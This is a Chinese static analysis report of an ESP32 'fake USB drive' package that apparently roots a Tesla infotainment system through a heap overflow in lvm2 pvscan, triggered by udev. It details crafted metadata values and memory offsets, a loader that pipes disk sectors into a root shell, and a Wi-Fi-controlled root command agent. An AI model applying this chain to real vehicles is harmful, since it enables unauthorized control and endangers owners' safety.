# 2026.26.300.12 root 实现

> esp32-lvm-gadget 静态分析报告

> [!IMPORTANT]
> **免责声明与授权说明**
>
> 1. **用途限定**：本文是针对特定文件包的**静态安全分析**，仅用于安全研究、漏洞机理理解与防御加固，**不构成对任何车辆或设备的入侵、改装或操作指导**。文中涉及的漏洞参数、偏移与利用链细节，仅为说明该文件包的工作原理。
> 2. **使用前提**：请勿将本文信息用于任何未经授权的车辆、设备或系统。任何验证性工作仅应在您本人合法所有、且不在公共道路上行驶的车辆上，或在隔离的台架 / 实验环境中进行，并遵守所在地法律法规（含车辆网络安全、计算机信息系统安全及出口管制相关规定）。
> 3. **责任豁免**：未经授权访问、控制或干扰车辆及其信息系统可能违反法律，并可能危及人身与财产安全。因误用、滥用本文信息或据此操作导致的任何直接或间接损失、人身伤害或法律责任，作者不承担任何责任。
> 4. **内容时效**：本文基于样本材料（文件自述针对 2026.26.300.12 系统）整理，不保证其准确性、完整性与时效性；相关漏洞或系统状态如已变化，以官方发布为准。
> 5. **授权许可**：除另有说明外，本文采用 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)（署名-非商业性使用-相同方式共享 4.0 国际）许可，完整条款见 [`LICENSE`](./LICENSE)。转载、引用须注明作者及本仓库链接、不得用于商业目的、衍生作品须以相同许可共享，且不得删除本声明。如需其他授权，请通过 GitHub Issue 联系作者。
> 6. **响应与沟通**：如您是厂商或安全响应方，希望就内容进行沟通或调整，请通过 GitHub Issue 联系作者。

> 分析对象：`esp32-lvm-gadget(1)(2).zip`
> 分析方式：仅解压 + 读取字节、解析结构、比对哈希，**未烧录、未运行、未在车机上执行任何操作**。
> **交互版（推荐先看这个）**：👉 [打开图解 + 小白操作台](https://kaiser-dmr.github.io/esp32-lvm-gadget-static-analysis/)（源码 [`docs/index.html`](./docs/index.html)，单文件、可离线双击打开）
> 附件：压缩包内的全部原始文件（Arduino sketch、头文件、候选表、三个 `.img.gz` 镜像、证据与说明文档）已原样放在 [`esp32-lvm-gadget/`](./esp32-lvm-gadget) 目录下，未作任何修改。

---

## 0. 结论速览

- 这是一个 **“ESP32-S3 伪装 USB 存储设备” + “伪造 LVM2 物理卷（PV）元数据”** 的二段式组合：ESP32 插到车机 USB 口后枚举成 128 MiB U 盘，车机 udev 对新增块设备调用 root 权限的 `lvm pvscan`；`pvscan` 解析盘上特意构造的 VG 元数据时发生堆越界写并劫持控制流，最终使 lvm2 进程（root）执行该 PV **扇区 0** 里的 shell 脚本。
- 扇区 0 脚本有两个版本：
  - **marker 版**（`B_66030_v3_blob.bin` / `usb_blob.h` / `usb_blob_ref6.h`）：把 `MARKER-7f3a9`、`id`、`uname -a` 写回 LBA 131072 与 `/tmp/lvm-pwned`，用于验证提权是否成功。
  - **agent 版**（`usb_blob_cmd.h`，**当前 `.ino` 实际编译的版本**）：从 LBA 131072 读出 ESP32 内存里常驻的 1777 字节 agent 脚本，`setsid /bin/sh` 后台拉起，进入“每秒轮询 LBA 131200 的命令信箱 → 以 root 执行 → 输出写回 LBA 131264/131328”的循环；操作者通过 ESP32 的 Wi-Fi 热点 + HTTP 接口下发命令、取回结果。
- 对特斯拉 2026.26.300.12 的可用性：包内 `CAR_ROOT_EVIDENCE.md` 自述在真车（`Linux infoz 5.4.302-INFOZ ... x86_64`，`69-dm-lvm.rules:87` 触发）上**第一个候选 `B_66030` 即命中**，marker 回读含 `uid=0(root)`。这是**自证材料**（仅一段汇总 JSON + 512 字节 marker 文本），无原始 `/events`、`dmesg` 或复现日志；而且该证据对应的是 marker 版 blob（`9712955f…`），并非当前 sketch 编译的 agent 版（`2c04da17…`）——两者 LBA 1..20 逐字节相同、仅扇区 0 不同，但“agent 命令通道在真车上跑通”这一点包内没有证据。
- 主要风险：无鉴权的 root 通道（固定热点口令 `lvmtest123`、HTTP 明文、GET 即可下发命令）；堆越界写对目标 lvm2 二进制与 udev 环境高度敏感，失配时 `pvscan` 崩溃；Wi-Fi 功耗可能导致 USB 供电不足掉电；无持久化、重启/拔掉即失效。

---

## 1. 包内清单

| 文件 | 大小 | 角色 |
|---|---|---|
| `esp32-lvm-gadget.ino` | 14,975 B | 固件主体：USB MSC gadget + Wi-Fi AP + HTTP 控制面 + 内嵌 agent 脚本 |
| `usb_blob_cmd.h` | 66,132 B | **当前 sketch include 的** 21 扇区 blob（agent 版扇区 0），sha256 `2c04da17…` |
| `usb_blob.h` | 66,342 B | 未被引用的旧 blob（carfix 元数据，marker 版扇区 0），sha256 `602fabf4…` |
| `usb_blob_ref6.h` | 66,149 B | 未被引用的参考 blob（ref6 元数据，marker 版扇区 0），sha256 `0e9b7d9f…` |
| `usb_candidates.h` | 2,958,275 B | 未被引用的 44 个候选 blob 表（A/B 两种布局 × 22 个 filter 偏移），供旧版固件“自动轮询候选”用 |
| `B_66030_v3_blob.bin` | 10,752 B | 与 `B_66030_v3.img.gz` 前 21 扇区一致、且与 `usb_candidates[0]` 一致的 blob（sha256 `9712955f…`，即证据里的“胜出候选”） |
| `B_66030_v3.img.gz` | 132,157 B | 解压后 128 MiB 全镜像（sha256 `5246e502…`），仅 15 个非零扇区 |
| `B_66030_agent.img.gz` | 132,166 B | 解压后 128 MiB 全镜像，头部与 `usb_blob_cmd.h` 一致（agent 版） |
| `e300_carfix_v3.img.gz` | 132,161 B | 解压后 128 MiB 全镜像，头部与 `usb_blob.h` 一致（carfix 版） |
| `candidates.txt` | 4,126 B | 44 个候选的 `名字 F=filter偏移 blobsha` 清单 |
| `CAR_ROOT_EVIDENCE.md` | 1,695 B | 真车成功证据（自述） |
| `README.md` | 4,778 B | 使用说明（**多处与当前代码不一致**，见 §6） |

三个 `.img.gz` 解压后均为 128 MiB，**非零扇区都只有 15 个**：`0, 1, 8..20`（即 0、512、4096..10752），其余全零——与固件“blob + 全零合成”的设计一致，全镜像对固件运行并非必需（固件只内嵌前 10,752 字节）。

---

## 2. 虚拟磁盘（128 MiB）的扇区布局

`BLOCK_COUNT = 262144`，`SECTOR_SIZE = 512` → 128 MiB。读路径按优先级合成：全零 → blob（`pos < 10752`）→ agent 脚本区 → 命令扇区；各区域互不重叠。

| LBA | 偏移 | 内容 | 读/写行为 |
|---|---|---|---|
| 0 | 0 | **stage-1 shell 脚本**（marker 版或 agent loader 版） | 只读自 blob；主机写入不被捕获 |
| 1 | 512 | `LABELONE` LVM2 PV 标签 + `LVM2 001` 头 | 同上 |
| 2..7 | 1024..4095 | 全零 | — |
| 8 | 4096 | `mda_header`（MDA 头） | — |
| 9..10 | 4608..5631 | 旧元数据残留（seqno 1，vgcreate 产物，751 B + 零） | — |
| 11..20 | 5632..10719 | **活动元数据（seqno 2，5088 B，恶意 VG）** | — |
| 131072..131075 | — | **agent 脚本**（1777 B，来自固件常量 `AGENT_SCRIPT`，`AGENT_MAX=8192`） | 读由 ESP32 提供；写不改变内容（只记事件） |
| 131200 | — | **命令信箱**：`id\n<cmd>` 空格填充到 512 B（`g_cmd_sector`，仅 RAM） | 读返回 RAM 内容；HTTP `/cmd` 写入 |
| 131264..131295 | — | **命令输出**（32 扇区 = 16 KiB，`g_out`，仅 RAM） | 主机写入被捕获进 `g_out` |
| 131328 | — | **命令状态**：`<id> <rc>`（`g_stat`，仅 RAM） | 主机写入被捕获进 `g_stat` |
| 131400/131408/131416/131424/131432/131440/131448 | — | agent 的 1 字节进度标志（`X A 1 2 3 4 5`） | 仅记入 `/events`（`W lba=… len=1`），内容不捕获 |

> 注意：agent 写 131400+ 这些“进度标志”没有任何回读通道；`/events` 只能看到发生过一次单字节写。另外 loader 写 `131329`（`L 标志`）恰好落在 `STAT_LBA=131328` 覆盖范围之外（`[131328·512, +512)`），同样只体现为事件。

### 2.1 Blob 的内部结构（以当前 `usb_blob_cmd.h` 为例）

- **LBA 0**：shell 脚本，非零字节 0..461。agent loader 版逻辑：
  1. 设 `PATH`；`D="$0"`（若 `$0` 不是块设备则回退 `/dev/sda`）并 `export D`；
  2. `printf L | dd of="$D" bs=512 seek=131329 conv=notrunc,sync,fsync` —— 写“loader 已跑”标志；
  3. 若 `/usr/bin/setsid` 可执行：`( dd if="$D" bs=512 skip=131072 count=16 | /usr/bin/setsid /bin/sh ) </dev/null >/dev/null 2>&1 &`；否则去掉 `setsid`；
  4. `exit 0` —— 让 lvm2 看到的子进程退出码为 0，不引起上层报错。
  - marker 版脚本：`S="MARKER-7f3a9\n$(id)\n$(uname -a)"`，先写 `/tmp/lvm-pwned`，再依次尝试 `/bin/dd`、`/usr/bin/dd`、`/sbin/dd`、`/usr/sbin/dd`、busybox dd、`dd` 把 `S` 写到 `"$D"` 的 `seek=131072`。
- **LBA 1**（LABELONE）：`id="LABELONE"`、`sector_xl=1`、`crc=0xb654dc45`、`offset_xl=0x20`、`type="LVM2 001"`；PV UUID `a0sEOO-TyUg-7yKW-y5kI-vf12-33AH-Kcl0Hc`；`device_size=134217728`；数据区 `offset=0x100000`。
- **LBA 8**（mda_header）：`checksum=0x04ee300c`、magic ` LVM2 x[5A%r0N*>`、`version=1`、`start=4096`、`size=0xff000`(1,044,480)；`raw_locns[0]`：`offset=0x600`、`size=0x13e0`(5088)、`checksum=0xce1cfdde`；`raw_locns[1]` 为空。
  - `4096 + 0x600 = 5632` → 正好指向 LBA 11..20 的活动文本（5088 字节，到 10720 止，10720..10752 补零）。
- **LBA 9..10**：一份 751 字节的旧 VG 文本（`seqno = 1`，单个 PV `pv0`，UUID 与盘上 PV 一致，`pe_count = 31`，`description = "Write from vgcreate …"`），是制作镜像时 `vgcreate` 的残留，`raw_locns` 并不引用它。
- **LBA 11..20**：活动 VG 文本（`seqno = 2`，`testvg`）—— 真正的载荷（见 §4）。

### 2.2 四个 blob 的关系

| Blob | 扇区 0（stage-1） | LBA 1..20 | 备注 |
|---|---|---|---|
| `B_66030_v3_blob.bin` | marker 版 | 基准（v3） | 证据中的胜出候选 `B_66030`（`usb_candidates[0]`） |
| `usb_blob_cmd.h` | agent loader 版 | **与基准逐字节相同**（仅扇区 0 差 438 字节） | 当前 `.ino` 使用 |
| `usb_blob.h`（carfix） | marker 版（同基准） | 仅 16 字节不同：MDA checksum / raw_locn checksum 重算 + `pe55/59/61` 各 +8/+16/+16（`417287…` 那组变成 `268363004 / 268132884 / 266562689`），另有 creation_time 等文本数字变化 | 被 `usb_blob.h` 注释为 "carfix metadata (pe 49/55/59/61 retuned)" |
| `usb_blob_ref6.h` | marker 版（同基准） | 类似地改了 17 字节（checksum + `pe49/55/61` 等） | "reference 6.1 lvm image" 的调参版本 |

> `usb_blob_cmd.h` 与 `B_66030_v3_blob.bin` 的**元数据完全一致**，因此“B_66030 在真车命中”的结论对 exploit 数据部分是直接适用的；差别只在扇区 0 的后续动作。

---

## 3. 固件（`esp32-lvm-gadget.ino`）关键实现逻辑

### 3.1 角色与平台

- 目标板 Waveshare ESP32-S3-RS485-CAN（ESP32-S3R8、16 MB Flash、8 MB OPI PSRAM），ESP32 Arduino core 3.x，**USB Mode 必须为 USB-OTG (TinyUSB)**（代码里对 `ARDUINO_USB_MODE==1` 直接 `#error`），且 CDC/MSC/DFU On Boot 全关，以免与自建 `USBMSC` 冲突。
- `setup()`：注册 `onRead/onWrite/onStartStop`，`mediaPresent(true)`、`isWritable(true)`，`MSC.begin(262144, 512)` 必须在 `USB.begin()` 之前；随后开 `WIFI_AP` 热点（SSID `lvm-gadget` / 口令 `lvmtest123`）并注册 HTTP 路由。
- 注释声称 RS485（GPIO17/18/21）与 CAN（GPIO15/16）不冲突，但 **sketch 完全未使用 CAN/RS485**，只做 USB MSC + Wi-Fi/HTTP。

### 3.2 USB MSC 回调

- `msc_read(lba, offset, buf, bufsize)`：
  1. `memset(buf,0,bufsize)`；
  2. 若 `pos < 10752`，从 `usb_blob_cmd` 拷入重叠部分；
  3. 若与 agent 区重叠（`131072·512` 起 `g_agent_len=1777` 字节），从 `AGENT_SCRIPT` 拷入；
  4. 若与命令扇区重叠（`131200·512` 起 512 字节），**在 `portENTER_CRITICAL` 内**从 `g_cmd_sector` 拷入；
  5. 更新遥测：`g_reads++`、`first_read_lba`，以及 `read_sector0`（跨 LBA 0）、`read_label`（跨 LBA 1）、`read_mda`（与 4096..10752 相交）、`read_other`（`end > 10752`），并压入 160 条环形事件（`'R', lba, len, off`）。
- `msc_write(...)`：`g_writes++`；仅当写区间与 `g_out`（LBA 131264 起 16 KiB）或 `g_stat`（LBA 131328 起 512 B）重叠时拷贝并抬高 `g_out_len/g_stat_len`；其余写只记事件（`'W'`）。主机写入**不落任何持久介质**。
- `msc_start_stop(...)`：只记 `'S'` 事件并返回 true。
- 并发：USB 回调任务与 `loop()` 的 HTTP 处理分属不同任务，共享状态均用自旋锁 `g_mux` 保护（`msc_write` 在临界区内做最多 16 KiB `memcpy`，属可接受的短临界区）。

### 3.3 HTTP 控制面（明文 HTTP，无任何鉴权）

| 路由 | 行为 |
|---|---|
| `GET /` | 汇总 JSON：`img:"B_66030"`、reads/writes、四个 read_* 布尔、startstop、first_read_lba、cmd_id、out_len |
| `GET /events` | 环形事件文本：`R/W ms=… lba=… off=… len=…`、`S ms=… power=… start=… eject=…` |
| `GET/POST /cmd` | 取参数 `x` 或 POST body；>480 字节截断；生成 `esp_random()` 的新 `id`；把 `"<id>\n<cmd>"` 以空格补满 512 字节写入 `g_cmd_sector`；清零 `g_out/g_stat` 及长度；返回 `ok id=… len=…` |
| `GET /out` | 若 `g_stat` 能 `sscanf("%lu %d")` 出 `sid rc` 且 `sid == 当前 id` 则 `STATUS=done`，否则 `pending`；返回 `STATUS/ID/RC/LEN` + 去掉尾部 NUL 的输出 |
| `GET /ui` | 极简网页 shell：输入命令 → `fetch('/cmd?x=…')` → 每 500 ms 轮询 `/out`，最多 300 次（约 150 s）后超时 |
| `GET /reset` | 清空计数与事件环 |

### 3.4 内嵌 agent 脚本（1777 字节，经 LBA 131072 提供给车机）

```
D="${D:-/dev/sda}"
printf X → LBA 131400                        # “agent 启动”
for d in /run/lvm /run /dev/shm /tmp /root /var/run; do 试探可写目录 T; done
[ -n "$T" ] && echo $$ > "$T/.lvmagent.pid"
printf A → LBA 131408                        # “agent 就绪”
while true; do
  blockdev --flushbufs "$D"                  # 清页缓存，保证读到最新命令扇区
  sec=$(dd if="$D" bs=512 skip=131200 count=1 iflag=direct)   # O_DIRECT 读命令信箱
  printf 1 → LBA 131416                      # 每轮心跳
  id=${sec%%"\n"*};  if 新 id 且非空:
      printf 2 → LBA 131424
      cmd=${sec#*"\n"}
      /bin/sh -c "$cmd" > "$T/.lvm.out" 2>&1   # 以 root 执行（结果落 $T 或 shell 变量）
      printf 3 → LBA 131432
      dd if=out of="$D" bs=512 seek=131264 count=32   # 输出写回 131264..131295
      printf 4 → LBA 131440
      printf '%s %s\n' "$id" "$rc" | dd to "$D" seek=131328   # 状态写回
      printf 5 → LBA 131448
      last="$id"
  sleep 1
done
```

要点与设计意图：
- **为什么用 `iflag=direct` + `blockdev --flushbufs`**：车机内核对块设备的读会走页缓存，若不绕过就永远读到旧命令；这是“用块设备当双向信箱”必须处理的一致性细节。
- **为什么 `setsid`**：udev 触发链路上的 `lvm pvscan` 退出后，其子进程可能被 udev/会话清理掉；`setsid` 让 agent 脱离原会话继续常驻。
- **为什么子进程 `</dev/null >/dev/null 2>&1`**：shell 本身是从管道（`dd | sh`）读脚本的，子进程若继承 stdin 会抢走脚本字节；同时避免污染 udev 的输出。
- 输出通道两分支：有可写 `$T` 用文件 + `dd if=file`（保留二进制）；没有则用 shell 变量（会丢尾部换行和 NUL）。

---

## 4. 恶意 PV 载荷的结构（`seqno = 2` 的 `testvg` 元数据）

文本位于偏移 5632..10719，5088 字节，划分为：

1. **VG 头**：`testvg`，`id` 固定、`seqno=2`、`format="lvm2"`、`extent_size=8192`、`max_lv=0`、`max_pv=0`。
2. **`physical_volumes`：17 个 PV（`pv0..pv16`）**，全部 `device="/dev/vdb"`（QEMU 实验痕迹），全部 `pe_start=2048`、`dev_size=262144`：
   - `device_id` 被刻意做出长度差异：`pv0..pv15` 为 16 字符（`a0a0…`、`a1a1…` … `afaf…`），`pv16` 为 32 字符（`b0b0…`×16），`pv3` 为空串 `""`；
   - `pe_count` 取极端值：`pv0/pv1 = 65536`，`pv2、pv5..pv16 = 268435456`，`pv3、pv4 = 4294967295 (0xFFFFFFFF)`；
   - 这些值不构成一个自洽的 VG（VG 内的 `pv0` id 是 `abc000-…`，与盘上标签的 `a0sEOO-…` 不一致），说明该元数据**不是给 lvm2 正常使用，而纯为解析期内存布局与整数极值而造**；`device_id` 的两种长度与大量 PV 条目是典型的堆喷/堆布局整形（lvm2 会为每个 `device_id`、每个 PV 结构分配独立堆块）。
3. **`logical_volumes`：`testlv`，1 个 segment**：
   - `extent_count=1`，`type="striped"`，`stripe_size=8192`；
   - **`stripe_count = 357913942`**（`0x15555556`，≈3.58 亿），而紧随其后的 **`stripes` 列表只给了 62 项**（`"pvN", start_extent` 对），两者严重不一致；
   - 62 项里前 37 项（索引 0..36）呈 `pvN, 0/1` 的规整形态（`pv5,1` `pv6,1` `pv7,1` `pv0,0`×… `pv8,1` `pv9,1` … `pv2,1`，像是按 4 项一组的重复模板）；从索引 38 起出现非 0/1 的数值（`pv0,57408`、`pv1,65520`、`pv0,57240`、`pv1,64640`、`pv3,320319`、`pv4,417287`、`pv3,319975`、`pv3,319967`、`pv3,319959`），并在其中夹入 4 个极大的 extent 值（下表按 0 起编号，共 62 项）：
| 0 起索引 | 条目 | 十六进制 | 备注 |
|---|---|---|---|
| 49 | `"pv4", 417287` | `0x65e07` | `pe49`；= F − 0x230，随 filter 偏移线性变化 |
| 55 | `"pv2", 268362996` | `0xffee4f4` | `pe55`；A 布局时 +8 → 268363004 |
| 59 | `"pv2", 268132868` | `0xffb6204` | `pe59`；A 布局时 +16 → 268132884 |
| 61 | `"pv2", 266562673` | `0xfe36c71` | `pe61`；A 布局时 +16 → 266562689 |

   - 证据文档把这四个关键位置称作 `pe49 / pe55 / pe59 / pe61`，并写明 **`pe49 = 0x65e07`、`pe55 = 0xffee4f4`、`pe59 = 0xffb6204`、`pe61 = 0xfe36c71`**，且对 A/B 布局变体与不同 filter 偏移重新调参。
   - 其余非 0/1 数值（`57408/65520/57240/64640`、`320319/319975/319967/319959`）出现在相邻位置（索引 38、41、42、43、48、50、58、60），数量级上像“被挪位的原偏移”“被重复引用的邻近值”，也在各候选间保持不动——它们与 4 个 pe 值共同构成越界写出的“指针/长度载荷”。
4. 末尾 `# Generated by LVM2 version 2.03.31(2) (2025-02-27)`、`creation_host = "Linux (none) 5.4.265-PLK …"`、`description = "Write from lvcreate … --stripes 1 testvg"` 等，暴露了制作过程：先在 5.4 自建内核（PLK）的 QEMU 里 `vgcreate`/`lvcreate` 生成合法镜像，再手工把 PV 数、`device_id`、`stripe_count`、`stripes` 列表、`pe_count` 改成恶意值并重算校验和。

### 4.1 `pe` 参数与候选表的规律（直接算出来的）

| 候选 | filter 偏移 F | pe49 | pe55 | pe59 | pe61 |
|---|---|---|---|---|---|
| `B_66030`（`usb_candidates[0]`） | 0x66030 | 417287 = 0x65e07 | 268362996 | 268132868 | 266562673 |
| `A_65e90` | 0x65e90 | 416871 = F−0x230 | 268363004 (+8) | 268132884 (+16) | 266562689 (+16) |
| `B_66050` | 0x66050 | 417319 | 268362996 | 268132868 | 266562673 |
| `A_661b0` | 0x661b0 | 417671 | 268363004 | 268132884 | 266562689 |

- **pe49 = F − 0x230**（对 22 个 filter 偏移线性对应），即 pe 数值里直接编码了“目标里 `cmd->filter` 字段的偏移”；
- **A 布局 vs B 布局**：A（`usb_candidates.h` 注释：“user 300.12 rootfs，arch=0x7d90 back=0x7db0”）相对 B（“lab reconstructed rootfs，arch=0x7d88 back=0x7da8”），`pe55/pe59/pe61` 分别 +8/+16/+16，正好对应 `archive_params`/`backup_params` 两个指针各右移 8 字节后的连带变化；
- 由此可证：这 4 个 extent 数值**不是真的“盘上 extent 号”**，而是越界写进相邻堆对象（`cmd_context` 一带）的“受控数据”，用来重定位 `archive_params` / `backup_params` / `filter` 等指针；`F` 的 22 个候选（0x65e90…0x661b0）是在不知道确切编译产物时对 `cmd->filter` 偏移做的扫描。

### 4.2 候选表 `usb_candidates.h` / `candidates.txt`

- 44 = 2 种布局（A/B）× 22 个 filter 偏移；每个 blob 10,752 字节，扇区 0 完全相同（都是 marker 版，sector0 sha 前缀 `4d4fcd97…`），只有元数据里的 checksum 与 pe 数值不同；`candidates.txt` 里的 `blobsha` 与表内 44 个 blob 的 SHA-256 一一对应（已核对首、尾与中间若干）。
- `CAR_ROOT_EVIDENCE.md` 记录“auto-cycling 候选索引 0，第一个候选即命中”，并给出 `img:"B_66030", cand:0, total:44, next:0, found:true, auto:true` 的旧固件汇总 JSON。
- **但当前 `.ino` 只 include `usb_blob_cmd.h`（B_66030 + agent loader），没有候选轮询逻辑**——`usb_candidates.h` 是死代码，不再参与编译。

---

## 5. 实现原理（从文件内容能确定的部分 + 标注推断的部分）

### 5.1 攻击链

1. **物理接入**：ESP32-S3 板 Type-C 插入车机 USB-C 口，由车机 5V 供电；板子以 USB MSC 设备枚举（vendor `ESP32`、product `LVM2-PV-Debug`、可写、128 MiB）。
2. **车机内核**：`usb-storage` 绑定，新增 `/dev/sda`（证据里为 `/dev/sda`）。
3. **udev 触发（root）**：证据给出 `/usr/lib/udev/rules.d/69-dm-lvm.rules:87` 执行
   `/usr/sbin/lvm pvscan --cache --listvg --checkcomplete --vgonline --autoactivation event --udevoutput --journal=output /dev/sda`。
   这条规则在主流发行版里就是“对新增块设备做 LVM 自动激活”的入口；`--checkcomplete` 让它去读盘上的 LVM 元数据，因此**不需要挂载、不需要文件系统**，只要设备被 udev 识别为块设备就会走到解析器。
4. **解析器读盘**（`pvscan` 以 root 运行）：
   - 读 LBA 1 → `LABELONE`，认作 LVM2 PV（`blkid`/lvm 都靠它）；
   - 读 LBA 8 → `mda_header`，按 `raw_locns[0]` 定位到偏移 5632、长度 5088 的 VG 文本；
   - 文本导入器解析 `testvg`：17 个 PV + 1 个 striped LV，`stripe_count=357913942`、`stripes` 62 项。
5. **触发内存破坏（推断细节）**：`stripe_count` 与实际 62 项 `stripes` 列表严重不符，而 lvm2 2.03.31 的 striped 段导入路径**未拒绝这种不一致**：按声明的 `stripe_count` 做长度/容量计算（`0x15555556` 这类取值在 32 位乘法下恰好回绕到极小值，例如 `0x15555556 × 12 = 2^32 + 8`），随后按 `stripes` 列表逐项写入（62 项 × `{lv 指针, start_extent}`），在远小于所需的空间上形成**线性堆越界写**；越界区域覆盖相邻堆块（`cmd_context` 及其子结构、字符串等）。
   - 包内没有 lvm2 二进制与逆向说明，**无法仅凭文件确认具体越界发生在哪个函数、以及 62 项中哪些字段以何种顺序写入**；但“`stripe_count` 取 0x15555556 这类长度回绕值 + 62 项列表 + `pe` 值随 `cmd->filter/archive_params/backup_params` 偏移联动调参”三点，足以判定是一条**堆越界写 → 相邻 `cmd_context` 指针覆盖**的利用链。
6. **控制流劫持（推断）**：证据文档明确给出被覆盖对象字段的偏移：`cmd->archive_params = cmd+0x7d88`（B）/`cmd+0x7d90`（A）、`cmd->backup_params = cmd+0x7da8` / `0x7db0`、`cmd->filter = cmd+0x66030`（不同候选 0x65e90..0x661b0），并说明 `cmd->filter` 处还受 **udev 环境变量个数**影响（“udev env count 32/33；车机 5.4 内核无 `DISKSEQ`，故 32 个”）——说明该利用依赖 `pvscan` 启动时堆上 udev 环境块的大小/布局，属于**布局敏感型 exploit**。
   - README 把“成功”描述为“exploit 到了 `exec_cmd`”，且载荷扇区 0 的脚本以 `$0` 取设备路径、回退 `/dev/sda`，说明被劫持后 lvm2（或其 fork 出的子进程）**以设备路径为 argv[0] 执行了扇区 0 的脚本**（内核按 `#! /bin/sh` 解释）。具体是覆盖了哪个用于 `exec` 的路径字符串/函数指针，**文件未交代，只能推断**。
7. **提权结果**：`pvscan` 是 udev 从 root 启动的，于是脚本以 **uid=0** 执行：
   - marker 版：`echo "$S" | dd of="$D" bs=512 seek=131072` 把 `MARKER-7f3a9\nuid=0(root) gid=0(root)\nLinux infoz 5.4.302-INFOZ …` 写回设备（旧固件把 LBA 131072 的写入捕获成 `/marker`），并尝试写 `/tmp/lvm-pwned`；
   - agent 版：`dd if="$D" skip=131072 count=16 | setsid /bin/sh`，从 ESP32 取 agent 脚本常驻，`exit 0` 掩盖痕迹。
8. **交互回路（agent 版）**：Mac/手机连 `lvm-gadget` 热点 → `GET /cmd?x=…` 把 `id\ncmd` 写进 ESP32 RAM 的 `g_cmd_sector` → 车机 root agent 每秒 O_DIRECT 读 LBA 131200 → 发现新 id → `/bin/sh -c` 执行 → stdout/stderr 写到 LBA 131264..131295（16 KiB）→ 状态写到 LBA 131328 → ESP32 在 `msc_write` 里捕获进 RAM → `GET /out` 取回（`STATUS=done` 表示 `sid==当前 id`）。

### 5.2 两次“为什么能跑起来”的关键点

- **为什么只需块设备、不需文件系统/挂载**：udev 的 `69-dm-lvm.rules` 会对任意新增块设备调用 `lvm pvscan`；`blkid`/lvm 只看 LBA 1 的 `LABELONE` 与 MDA，不看分区表与文件系统。所以 128 MiB 的“全零盘 + 21 个非零扇区”完全够用。
- **为什么载荷是“扇区 0 的文本脚本”**：LVM2 PV 的数据区起点是 `0x100000`（1 MiB，`disk_locn offset=0x100000`），但 **LBA 0 并不在 LVM2 的元数据校验范围内**（`LABELONE` 在 LBA 1、MDA 在 LBA 8+），扇区 0 属于“设备引导扇区”位置，放什么都不会破坏 PV 的合法性校验；它只作为“被 lvm2 当命令执行”的脚本载体，因此可以自由替换成 marker 或 agent loader。
- **为什么“全零也能读”**：真实 128 MiB 镜像里非零扇区只有 15 个，ESP32 无需存 128 MiB，只需内嵌 10,752 字节，其余读返回 0——这也是它能塞进 16 MB Flash 的原因。

---

## 6. 文档与代码的不一致（静态比对发现）

| 文档说法 | 实际代码/文件 | 影响 |
|---|---|---|
| README：「同目录需有 `usb_blob.h`」「`usb_blob.h` 保存前 21 个扇区」 | `.ino` include 的是 `usb_blob_cmd.h` | 按 README 准备文件会编译失败或用到旧 marker 版 |
| README：「payload 使用 v2 版本」「镜像来源 `/tmp/usb_v2.img`」 | 实际 blob 文本与 `usb_blob.h` 注释均为 **v3** | 版本描述过期 |
| `.ino` 头部注释：「LBA 256..271 agent 脚本」 | 代码 `AGENT_LBA = 131072` | 注释过期 |
| README 遥测字段 `marker`、`/marker` 路由、`found/auto/cand/total` 字段 | 当前 `/` 无 `marker` 字段，无 `/marker` 路由，无 `cand/found/auto` 字段 | `/marker` 与旧汇总 JSON 属旧固件，按 README 调试会 404 |
| CAR_ROOT_EVIDENCE 的 marker 来自「LBA 131072 被写入」 | 现固件把 LBA 131072 当 agent 脚本区（读），且不捕获该 LBA 的写入内容 | 旧证据无法直接证明“agent 版 + 现固件”在真车成功 |
| README 称 44 候选可「auto-cycling」 | 现 `.ino` 无候选轮询、无 `usb_candidates.h` 引用 | 现行固件只认 `B_66030` 一个配置 |

这些不一致不影响对原理的判断，但说明该包是**多次迭代后的混合快照**，文档滞后于代码。

---

## 7. 前置条件

**硬件/固件侧（文件明确）**

1. ESP32-S3 板（16 MB Flash + 8 MB OPI PSRAM，如 Waveshare ESP32-S3-RS485-CAN），USB-C 走原生 USB OTG。
2. Arduino core 3.x：Board=ESP32S3 Dev Module、USB Mode=**USB-OTG (TinyUSB)**、USB CDC/MSC/DFU On Boot=Disabled、PSRAM=OPI、16M 分区方案。
3. 能编译烧录（BOOT+RESET 进 ROM 下载模式）；烧录后板子以 5V 从车机 USB-C 取电（若 Wi-Fi 发射导致掉电，可改 7–36V 端子供电）。
4. 操作端能连上 `lvm-gadget` 热点（口令固定）并访问 `192.168.4.1`。

**目标车机侧（文件明确 + 推断）**

5. 车机 USB-C 口支持 **host 模式 + 数据**（能枚举 USB Mass Storage，并挂 `usb-storage` 驱动）。
6. 车机运行 udev，且存在 `69-dm-lvm.rules` 一类规则会对新增块设备调用 root 的 `lvm pvscan`（证据：`69-dm-lvm.rules:87`，`--checkcomplete --vgonline --autoactivation event --udevoutput`）。
7. lvm2 为 **2.03.31** 且未经修复（元数据生成版本与证据均指 2.03.31；修复后版本不会按此方式越界）。
8. **布局命中**：目标 rootfs 的 lvm2 构建（A 或 B 布局，`cmd_context` 字段偏移）、`cmd->filter` 偏移（0x65e90..0x661b0 之一）、启动时 udev 环境变量个数（无 `DISKSEQ` 的 5.4 内核为 32）三者必须同时匹配；当前固件固定为 `B_66030`（B 布局、F=0x66030、env=32）。
9. 设备需被 udev 以 `/dev/sda`（或脚本 `$0` 能拿到的块设备路径）处理；agent 默认回退 `/dev/sda`。
10. 目标系统存在 `/bin/sh`、`dd`、`blockdev`（可选 `/usr/bin/setsid`），且 `/run` `/dev/shm` `/tmp` `/root` `/var/run` 至少一个可写；命令执行依赖 `PATH` 内工具（`dd`、`blockdev`）。
11. 目标内核 5.4（证据）——若内核升级到带 `DISKSEQ` 的版本（udev 环境变量多一个），或 lvm2/udev 规则更新，载荷会失配。

**未包含在包内、但顺利使用所依赖的外部知识**

12. 需要知道/猜到 Wi-Fi 口令与 HTTP 接口（README 有写）；不需要车机端任何账号。
13. 仅凭本包无法验证对其它软件版本（如 2026.26.x 后续小版本、改版硬件）是否有效。

---

## 8. 限制

**exploit 本身**
- 只针对**确切 lvm2 构建 + 确切 udev 环境 + 确切堆布局**；换版本/换 rootfs 变体/环境变量数量变化即失败，失败形态通常是 `pvscan` 崩溃（SIGSEGV）而非提权。
- 未修复的越界写只覆盖 62 个 `{pointer, extent}` 项，越界距离/落点由声明 `stripe_count` 与分配策略决定，对堆状态极敏感（其他 udev 变量、locale、LVM 配置、环境差异都可能改变布局）。
